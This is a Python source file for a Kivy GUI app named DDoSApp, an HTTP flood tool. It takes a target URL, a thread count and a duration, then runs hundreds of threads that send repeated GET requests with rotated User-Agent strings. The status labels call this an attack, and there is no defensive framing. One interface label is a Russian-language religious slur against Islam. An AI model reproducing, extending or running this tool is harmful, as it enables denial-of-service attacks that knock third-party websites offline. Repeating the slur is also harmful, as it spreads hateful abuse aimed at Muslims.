from kivy.app import App
from kivy.uix.boxlayout import BoxLayout
from kivy.uix.floatlayout import FloatLayout
from kivy.uix.textinput import TextInput
from kivy.uix.button import Button
from kivy.uix.label import Label
from kivy.graphics import Color, RoundedRectangle, Border
from kivy.animation import Animation
from kivy.core.window import Window
import threading, requests, random, time

Window.clearcolor = (0.04, 0.04, 0.04, 1)

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36",
]

class GlassPanel(BoxLayout):
    def __init__(self, **kwargs):
        super().__init__(**kwargs)
        self.padding = [18, 18, 18, 18]
        self.spacing = 12
        with self.canvas.before:
            Color(0.16, 0.16, 0.16, 0.72)
            self.rect = RoundedRectangle(radius=[22])
            Color(0.9, 0.9, 0.9, 0.18)
            self.border = Border(radius=[22])
        self.bind(pos=self._update, size=self._update)

    def _update(self, *args):
        self.rect.pos = self.pos
        self.rect.size = self.size
        self.border.pos = self.pos
        self.border.size = self.size

class DDoSApp(App):
    running = False

    def build(self):
        self.title = "@gothfeelsss"
        root = FloatLayout()

        panel = GlassPanel(orientation='vertical', size_hint=(0.9, 0.55), pos_hint={'center_x': 0.5, 'center_y': 0.55})

        title = Label(text="@gothfeelsss", font_size=28, bold=True, color=(1, 1, 1, 1), size_hint_y=0.15)
        panel.add_widget(title)

        label_url = Label(text="Аллах пидор", font_size=16, color=(0.8, 0.8, 0.8, 1), size_hint_y=0.1)
        panel.add_widget(label_url)

        self.url = TextInput(
            hint_text="http://...", multiline=False, font_size=18,
            background_color=(0.25, 0.25, 0.25, 0.85),
            foreground_color=(1, 1, 1, 1), cursor_color=(1, 1, 1, 1),
            padding=[14, 12], size_hint_y=0.2
        )
        panel.add_widget(self.url)

        self.threads = TextInput(
            hint_text="Потоки (100-500)", multiline=False, font_size=16,
            input_filter='int', background_color=(0.25, 0.25, 0.25, 0.85),
            foreground_color=(1, 1, 1, 1), cursor_color=(1, 1, 1, 1),
            padding=[14, 12], size_hint_y=0.16
        )
        panel.add_widget(self.threads)

        self.duration = TextInput(
            hint_text="Время (сек)", multiline=False, font_size=16,
            input_filter='int', background_color=(0.25, 0.25, 0.25, 0.85),
            foreground_color=(1, 1, 1, 1), cursor_color=(1, 1, 1, 1),
            padding=[14, 12], size_hint_y=0.16
        )
        panel.add_widget(self.duration)

        self.status = Label(text="Готов", font_size=14, color=(0.7, 0.7, 0.7, 1), size_hint_y=0.1)
        panel.add_widget(self.status)

        self.btn = Button(
            text="ТРАХНУТЬ", font_size=22, bold=True,
            background_normal='', background_color=(0.85, 0.85, 0.85, 0.9),
            color=(0.05, 0.05, 0.05, 1),
            size_hint_y=0.24
        )
        self.btn.bind(on_press=self.start)
        self.btn.bind(on_press=self.animate_press)
        panel.add_widget(self.btn)

        root.add_widget(panel)
        return root

    def animate_press(self, instance):
        Animation(background_color=(0.6, 0.6, 0.6, 0.9), duration=0.08).start(instance) + \
        Animation(background_color=(0.85, 0.85, 0.85, 0.9), duration=0.25).start(instance)

    def start(self, *_):
        if self.running:
            return
        target = self.url.text.strip()
        if not target:
            self.status.text = "URL пустой"
            return
        try:
            threads = int(self.threads.text or 300)
            duration = int(self.duration.text or 60)
        except ValueError:
            self.status.text = "Числа кривые"
            return
        self.running = True
        self.btn.text = "ИДЁТ АТАКА"
        self.status.text = f"Флуд: {target}"
        threading.Thread(target=self.flood, args=(target, threads, duration), daemon=True).start()

    def flood(self, target, threads, duration):
        end = time.time() + duration
        def worker():
            while time.time() < end:
                try:
                    requests.get(target, headers={"User-Agent": random.choice(USER_AGENTS)}, timeout=3)
                except Exception:
                    pass
        ts = [threading.Thread(target=worker, daemon=True) for _ in range(threads)]
        for t in ts: t.start()
        for t in ts: t.join()
        self.running = False
        self.btn.text = "ТРАХНУТЬ"
        self.status.text = "Готово"

if __name__ == "__main__":
    DDoSApp().run()
